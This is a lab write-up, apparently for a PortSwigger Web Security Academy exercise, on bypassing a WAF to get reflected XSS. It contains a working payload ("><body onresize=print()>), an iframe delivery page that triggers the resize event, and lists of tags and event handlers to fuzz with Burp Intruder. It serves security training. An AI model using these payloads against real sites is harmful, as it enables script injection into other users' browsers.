## Lab Information

- **Type:** Reflected XSS
    
- **Context:** HTML context
    
- **Functionality:** Search
    
- **Protection:** Web Application Firewall (WAF)
    
- **Goal:** Bypass the WAF and execute `print()`
    

---

## 1. Lab Description

This lab contains a **Reflected XSS** vulnerability in the search functionality.

The application uses a **WAF** that blocks most common HTML tags and event-handler attributes.

The objective is to find an HTML tag and event handler that are allowed by the WAF, then use them to execute:

```javascript
print()
```

---

## 2. Identify the Reflection

The vulnerable functionality is the search parameter:

```text
/?search=INPUT
```

The input is reflected into the HTML response.

The initial objective is to determine which HTML tags and attributes are blocked or allowed by the WAF.

---

## 3. WAF Behavior

Initial testing showed:

```text
<
```

was allowed.

The word:

```text
script
```

was also allowed individually.

However:

```html
<script>
```

was blocked.

This indicates that the WAF is detecting common XSS patterns rather than completely removing HTML input.

I also tested encoded versions, but they were blocked as well.

---

## 4. Enumerating Allowed Tags

Instead of repeatedly guessing payloads, I used **Burp Intruder** to test different HTML tags.

The important discovery was:

```html
<body>
```

was allowed by the WAF.

I then tested an event handler:

```html
<body onresize=alert(1)>
```

The request received a normal response, indicating that this tag/event combination was not blocked.

This was the key WAF bypass.

---

## 5. Why `<body onresize>`?

The important discovery was not simply `<body>`.

The useful combination was:

```html
<body onresize=...>
```

The `onresize` event can execute JavaScript when the element is resized.

Since the WAF was blocking many common tags and attributes but allowing this combination, it provided an alternative XSS execution vector.

---

## 6. Constructing the Payload

The payload needed to:

1. Break out of the existing HTML context.
    
2. Inject the allowed `<body>` element.
    
3. Use the allowed `onresize` event.
    
4. Execute `print()`.
    

The exploit URL used was:

```text
https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E
```

Decoded, the search payload is:

```html
"><body onresize=print()>
```

The initial:

```html
">
```

breaks out of the existing HTML context and allows the injected element to be interpreted as HTML.

---

## 7. Using the Exploit Server

Because the lab requires the exploit to execute in the victim's browser, the payload was hosted through the **Exploit Server**.

The exploit page contained:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>
```

The iframe loads the vulnerable search page.

---

## 8. Triggering `onresize`

The important part of the exploit is:

```html
onload=this.style.width='100px'
```

The iframe loads the vulnerable page.

Then the iframe's dimensions are changed:

```javascript
this.style.width='100px'
```

This causes the page to experience a resize event, triggering:

```html
<body onresize=print()>
```

Therefore:

```text
iframe loads
      ↓
onload executes
      ↓
iframe width changes
      ↓
resize event
      ↓
onresize executes
      ↓
print()
```

---

## 9. Final Exploitation Chain

```text
Search parameter
      ↓
Reflected into HTML
      ↓
WAF blocks common XSS
      ↓
Enumerate allowed tags/attributes
      ↓
<body> + onresize allowed
      ↓
Break out of HTML context
      ↓
Inject <body onresize=print()>
      ↓
Host exploit on Exploit Server
      ↓
Load vulnerable page inside iframe
      ↓
Resize iframe
      ↓
onresize event fires
      ↓
print()
```

---

## 10. Burp Intruder Methodology

When a WAF blocks common XSS payloads, don't immediately try random payloads.

Use Intruder to enumerate:

### HTML Tags

Examples:

```text
<script>
<img>
<svg>
<body>
<iframe>
<details>
<input>
<video>
<audio>
```

### Event Handlers

Examples:

```text
onload
onclick
onerror
onresize
onfocus
onmouseover
onanimationstart
```

The objective is to identify:

```text
Allowed tag
+
Allowed event handler
```

In this lab:

```text
<body>
+
onresize
```

was a working combination.

---

## 11. Important Lesson About WAFs

A WAF is not the same thing as proper output encoding.

A WAF may block:

```html
<script>
<img onerror=...>
<svg onload=...>
```

while still allowing another valid HTML/JavaScript execution path.

Therefore:

```text
Blocked payload ≠ XSS impossible
```

Instead, identify:

```text
What tags are allowed?
What attributes are allowed?
What event handlers are allowed?
What characters are filtered?
What encoding is decoded?
```

---

## 12. Key Findings

|Component|Finding|
|---|---|
|Vulnerability|Reflected XSS|
|Context|HTML|
|Protection|WAF|
|Functionality|Search|
|Blocked|Many common XSS tags/attributes|
|Allowed tag|`<body>`|
|Useful event|`onresize`|
|JavaScript|`print()`|
|Delivery|Exploit Server|
|Trigger|iframe resize|
|Result|`print()` executed|

---

## Final Payload

### Search payload

```html
"><body onresize=print()>
```

### URL-encoded

```text
%22%3E%3Cbody%20onresize=print()%3E
```

### Exploit Server payload

```html
<iframe src="https://LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>
```

Replace `LAB-ID` with the target lab domain.

---

## Core Takeaway

> **When a WAF blocks common XSS vectors, enumerate the allowed HTML tags and event handlers instead of relying only on standard `<script>`, `<img onerror>`, or `<svg onload>` payloads.**

For this lab, the successful path was:

```text
WAF bypass
   ↓
<body>
   ↓
onresize
   ↓
iframe resize
   ↓
print()
```